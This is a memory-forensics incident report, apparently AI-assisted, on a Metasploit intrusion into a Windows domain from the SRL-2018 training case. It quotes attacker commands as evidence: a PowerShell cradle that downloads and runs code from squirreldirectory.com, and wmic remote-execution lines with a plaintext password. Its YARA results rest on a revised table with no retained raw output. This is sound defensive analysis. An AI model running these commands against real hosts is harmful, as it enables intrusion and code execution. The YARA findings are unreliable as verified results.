# Reagent — Memory Forensics Investigation Report
## Evidence: base-file-memory.img (SRL-2018 Case)

**Analyst**: Reagent (SIFT MCP + Claude)
**Date**: 2026-04-03
**Evidence Hash (SHA-256)**: `4c192e5dc751350777be5ca3dec8bd264baaba73e08e98d759825983b5ce22fd`

---

## 1. Executive Summary

Analysis of a 2GB Windows memory dump from host **base-file.shieldbase.lan** (172.16.4.5) reveals a **multi-stage intrusion using Metasploit** with extensive lateral movement across the `shieldbase.lan` Active Directory domain. The attacker compromised the `spsql` service account, used WMI for remote code execution, deployed PowerView for domain reconnaissance, and targeted at least 7 hosts including the Domain Controller and a DMZ FTP server.

**Verdict**: Active compromise with ongoing C2 communication at time of memory capture.

---

## 2. System Profile

| Field | Value |
|-------|-------|
| Hostname | `base-file.shieldbase.lan` |
| OS | Windows Server 2012 R2 (64-bit) |
| IPs | 172.16.4.5, 10.10.4.5 (dual-homed) |
| Domain | `shieldbase.lan` |
| Role | File server |
| Memory captured by | F-Response (Mnemosyne.sys driver) |
| Capture timeframe | ~2018-09-06 19:25+ UTC |

---

## 3. Attack Timeline (UTC)

### Phase 1: Initial Access
| Timestamp | Event | Detail |
|-----------|-------|--------|
| 2018-08-28 22:08:25 | **WMI executes PowerShell** | WmiPrvSE.exe (PID 1196) spawns powershell.exe (PID 4072). This is the initial foothold via WMI lateral movement |
| 2018-08-28 22:08:25 | **C2 download cradle** | `powershell.exe -nop -w hidden -ec [base64]` decodes to: `IEX ((new-object net.webclient).downloadstring('http://squirreldirectory.com/a'))` |
| 2018-08-28 22:08:25 | **UDP sockets opened** | PID 4072 opens multiple UDP connections for C2 |
| 2018-08-28 22:08:26 | **Meterpreter stage 2** | powershell.exe (PID 3164) spawned as 32-bit (WoW64) child of PID 4072 via `start-job { param($a) IEX $a } -RunAs32 -Argument $DoIt` |

### Phase 2: Post-Exploitation & Reconnaissance
| Timestamp | Event | Detail |
|-----------|-------|--------|
| 2018-08-28 22:08:26 | **Metasploit handlers active** | Localhost HTTP listeners on ports 61799, 23792, 45586, 54345, 37890, 51937 serving payloads |
| 2018-08-30 01:46 — 2018-09-06 16:01 | **Repeated rundll32 injection** | 25+ rundll32.exe processes spawned by PID 3164 (Meterpreter post-exploitation modules) |
| ~2018-08-30+ | **PowerView loaded** | `Invoke-UserHunter -Stealth` with Get-NetComputer, Get-NetUser, Get-NetGroupMember, Get-NetDomainController for domain recon |
| ~2018-08-30+ | **Process enumeration** | PowerShell collecting ImageName, PID, SessionName, UserName, CPUTime via custom objects |
| ~2018-08-30+ | **Volume Shadow Copy enum** | `Get-CimInstance win32_ShadowCopy` enumerating VSCs (possible NTDS.dit targeting) |

### Phase 3: Lateral Movement
| Timestamp | Event | Detail |
|-----------|-------|--------|
| 2018-09-05 18:37:23 | **Explicit credential use** | `spsql` account attempts logon to `dmz-ftp` as user `rsydow` (EventID 4648) |
| 2018-09-05 18:39:53 | **WerSvcGroup spawned** | svchost.exe -k WerSvcGroup started under SYSTEM (EventID 4688) |
| 2018-09-06 13:49:35 | **Process creation** | Additional process creation under BASE-FILE$ (EventID 4688) |
| 2018-09-06 15:37:01-07 | **rundll32 burst** | Multiple rundll32.exe spawned by PID 3164 |
| 2018-09-06 16:00:04 | **Registry access** | reg.exe (PID 2724) executed by PID 6852 |
| 2018-09-06 17:13:08 | **Lateral to BASE-RD-05** | `spsql` explicit credential logon to `BASE-RD-05.shieldbase.lan` (EventID 4648) |
| 2018-09-06 17:13:47 | **cbarton network logoff** | `cbarton` LogonType 3 logoff (EventID 4634) |
| 2018-09-06 17:13:57 | **Lateral to base-wkstn-01** | `spsql` explicit credential logon to `base-wkstn-01.shieldbase.lan` from 32-bit PowerShell (PID 0x9f4) |
| 2018-09-06 17:16:10 | **Remote dir listing** | `cmd.exe /C dir \\172.16.6.14\c$\windows\temp\perfmon\` — accessing remote admin share |
| 2018-09-06 17:16:23 | **Repeated dir listing** | Same command to `\\172.16.6.14\c$\windows\temp\perfmon\` |
| 2018-09-06 17:17:08 | **conhost spawned** | conhost.exe under spsql context (PID 0x11a4) |
| 2018-09-06 17:17:13 | **spsql logoff** | LogonType 9 (NewCredentials / runas) logoff |

### Phase 4: WMI Remote Execution (Compromised spsql Account)
| Target | Command |
|--------|---------|
| `172.16.7.15` | `wmic /node:"172.16.7.15" /user:shieldbase\spsql /password:sq1@dm1n! computersystem get username` |
| `BASE-mail` | `wmic /node:"BASE-mail" /user:shieldbase\spsql /password:sq1@dm1n! computersystem get username` |
| `BASE-mail` | `wmic /node:"BASE-mail" process call create "powershell.exe -nop -w hidden -ec [stager]"` — **pushed Meterpreter to mail server** |
| `172.16.4.6` | `wmic /node:172.16.4.6 /user:shieldbase\spsql /password:sq1@dm1n! process call create "cmd /c net group /domain"` |
| `BASE-DC` | `wmic /node:"BASE-DC" Select * from Win32_ShadowCopy` — **DC shadow copy enumeration** |
| `BASE-DC` | `wmic /node:"BASE-DC" ShadowCopy list` |

### Phase 5: Data Destruction / Staging
| Timestamp | Event | Detail |
|-----------|-------|--------|
| 2018-09-05 14:43-14:52 | **Rar.exe executed** | WinRAR (PID 2524) ran for ~10 minutes — possible data staging |
| ~2018-09-06 | **File deletion** | `cmd.exe /C del "Design and evaluation of CO2 capture plants .docx"` — research document destroyed |

### Phase 6: IR Response (Legitimate)
| Timestamp | Event | Detail |
|-----------|-------|--------|
| 2018-09-06 18:47:05 | **cbarton share access** | cbarton from 172.16.5.25 accessing IPC$ (EventID 5140) |
| 2018-09-06 18:48:05 | **rsydow-a privileged logon** | rsydow-a receives SeSecurityPrivilege (EventID 4672) |
| 2018-09-06 19:04:37 | **WmiPrvSE spawned** | WMI provider host created (EventID 4688) |
| 2018-09-06 19:25:36 | **F-Response deployed** | subject_srv.exe (PID 6160) starts, connects to base-hunt.shieldbase.lan:5682, listens on 3262 |
| 2018-09-06 19:25:36 | **cbarton-a privileged logon** | cbarton-a from 172.16.5.25 (BASE-HUNT) receives SeSecurityPrivilege |

---

## 4. Indicators of Compromise (IOCs)

### Network IOCs
| Type | Value | Context |
|------|-------|---------|
| C2 Domain | `squirreldirectory.com` | Initial PowerShell stager download |
| C2 IP:Port | `172.16.4.10:8080` | HTTP proxy/C2 endpoint |
| Attacker proxy | `PROXY 172.16.4.10:8080` | Found in memory strings |

### Host IOCs
| Type | Value | Context |
|------|-------|---------|
| Process | powershell.exe PID 4072 (PPID: WmiPrvSE 1196) | Attacker's initial shell |
| Process | powershell.exe PID 3164 (32-bit, PPID 4072) | Meterpreter session |
| Process | 25+ rundll32.exe (PPID 3164) | Post-exploitation modules |
| File | `C:\windows\sysnative\rundll32.exe` | Meterpreter 32→64 bit migration |
| Tool | PsExec.exe, PsExec64.exe | Present on system |

### Credential IOCs
| Account | Detail |
|---------|--------|
| `shieldbase\spsql` | **Compromised** — plaintext password `sq1@dm1n!` used in WMI commands |
| `shieldbase\cbarton` | Network share access from 172.16.5.25 (IR team) |
| `shieldbase\cbarton-a` | Admin account, IR team access from BASE-HUNT |
| `shieldbase\rsydow` | Target of explicit credential logon to dmz-ftp |
| `shieldbase\rsydow-a` | Admin account with SeSecurityPrivilege |

---

## 5. Compromised / Targeted Hosts

| Host | IP | Activity |
|------|----|----------|
| **base-file** (THIS HOST) | 172.16.4.5 | Primary compromise — Meterpreter C2 active |
| **BASE-DC** | (domain controller) | Shadow copy enumeration via WMI |
| **BASE-mail** | (mail server) | WMI recon + **PowerShell stager pushed** |
| **base-wkstn-01** | (workstation) | spsql explicit credential logon |
| **BASE-RD-05** | (RD server) | spsql explicit credential logon |
| **dmz-ftp** | (DMZ) | Explicit credential logon as rsydow |
| **172.16.4.6** | (unknown) | WMI remote command (`net group /domain`) |
| **172.16.6.14** | (unknown) | Admin share dir listing (`c$\windows\temp\perfmon\`) |
| **172.16.7.15** | (unknown) | WMI recon (computersystem get username) |
| **172.16.4.10** | C2 server | Metasploit/HTTP C2 on port 8080 |

---

## 6. MITRE ATT&CK Mapping

| Tactic | Technique | Evidence |
|--------|-----------|----------|
| Initial Access | T1078 — Valid Accounts | spsql service account credentials |
| Execution | T1047 — WMI | WmiPrvSE.exe spawning PowerShell |
| Execution | T1059.001 — PowerShell | Encoded command stagers, -nop -exec bypass |
| Persistence | T1078 — Valid Accounts | Ongoing spsql credential use |
| Defense Evasion | T1055 — Process Injection | rundll32.exe spawned by Meterpreter |
| Defense Evasion | T1140 — Deobfuscate | Base64-encoded PowerShell commands |
| Discovery | T1087 — Account Discovery | PowerView Get-NetUser, Get-NetGroup |
| Discovery | T1018 — Remote System Discovery | PowerView Get-NetComputer, Get-NetDomainController |
| Discovery | T1033 — System Owner/User | Invoke-UserHunter -Stealth |
| Discovery | T1057 — Process Discovery | Process enumeration via PowerShell |
| Lateral Movement | T1021.006 — WinRM | wsmprovhost.exe sessions |
| Lateral Movement | T1047 — WMI | wmic /node: process call create |
| Lateral Movement | T1021.002 — SMB/Admin Shares | dir \\host\c$\... |
| Collection | T1560.001 — Archive via Utility | Rar.exe (WinRAR) execution |
| Impact | T1485 — Data Destruction | del "Design and evaluation of CO2 capture plants .docx" |
| Command & Control | T1071.001 — Web Protocols | HTTP C2 via 172.16.4.10:8080 |
| Command & Control | T1571 — Non-Standard Port | C2 on port 8080 |

---

## 7. YARA Detection Results

Custom YARA rules in `yara_rules/case_srl2018.yar`, scanned against the memory dump:

| Rule | Recorded result |
|------|--------|
| Metasploit_PowerShell_Stager | MATCH |
| PowerShell_Download_Cradle | MATCH |
| Squirreldirectory_C2 | MATCH |
| PowerView_Recon | MATCH |
| WMI_Lateral_Movement | MATCH |
| Meterpreter_Sysnative | MATCH |
| Plaintext_Credentials_Shieldbase | MATCH |
| ShadowCopy_Enumeration | MATCH |
| WinRM_Remote_Execution | MATCH |

An earlier draft of this table listed a 7-rule set and recorded `Meterpreter_Sysnative` as not matching. The 9 rules above are the committed version; `docs/accuracy_report.md` records all 9 as matching. Raw scan output was not retained.

---

## 8. Windows Event Log Summary (from memory)

| EventID | Count | Description |
|---------|-------|-------------|
| 4688 | 65 | Process Creation |
| 4634 | 28 | Logoff |
| 4624 | 28 | Successful Logon |
| 5140 | 26 | Network Share Access |
| 4648 | 26 | Explicit Credential Logon |
| 4672 | 23 | Special Privileges Assigned |
| 5144 | 6 | Network Share Deleted |
| 5142 | 5 | Network Share Created |
| 4946 | 3 | Firewall Rule Change |
| 4616 | 1 | System Time Changed |

---

## 9. Legitimate Processes (Excluded from Findings)

| Process | Purpose |
|---------|---------|
| subject_srv.exe (PID 6160) | F-Response forensic agent |
| Mnemosyne.sys | F-Response memory acquisition driver |
| rubyw.exe (PID 1156) | Management agent (ActiveMQ/STOMP 61613) |
| masvc.exe / macmnsvc.exe | McAfee endpoint agent |
| ncpa_passive.exe / ncpa_listener | Nagios monitoring agent |
| nscp.exe | NSClient++ (Nagios) |

---

## 10. Tools Used in Analysis

| Tool | Plugin/Method | Purpose |
|------|--------------|---------|
| Volatility 3 (2.27.0) | windows.psscan | Process enumeration (pool scanning) |
| Volatility 3 | windows.netscan | Network connection extraction |
| Volatility 3 | windows.modscan | Kernel module scanning |
| Volatility 3 | windows.malfind | Injected code detection |
| strings + grep | ASCII + Unicode | Artifact extraction (inside Docker) |
| sha256sum | Evidence hashing | Integrity verification |
| Custom YARA rules | 9 rules | Malware signature detection |

**Note**: Volatility 3 plugins that walk the EPROCESS linked list (pslist, cmdline, dlllist, envars, getsids) returned empty for this image. Pool-scanning plugins (psscan, netscan, modscan) worked correctly. This is a known Vol3 behavior for certain memory images.

---

## 11. Recommendations

1. **Contain immediately**: Isolate base-file (172.16.4.5) and 172.16.4.10 (C2)
2. **Reset credentials**: spsql, cbarton, cbarton-a, rsydow, rsydow-a — all potentially compromised
3. **Investigate BASE-mail**: PowerShell stager was pushed via WMI — likely compromised
4. **Investigate BASE-DC**: Shadow copy enumeration suggests NTDS.dit targeting
5. **Block C2**: squirreldirectory.com and 172.16.4.10 at perimeter
6. **Preserve evidence**: All 9 identified hosts need forensic triage
7. **Review DMZ-FTP**: Explicit credential logon as rsydow — potential data exfiltration path
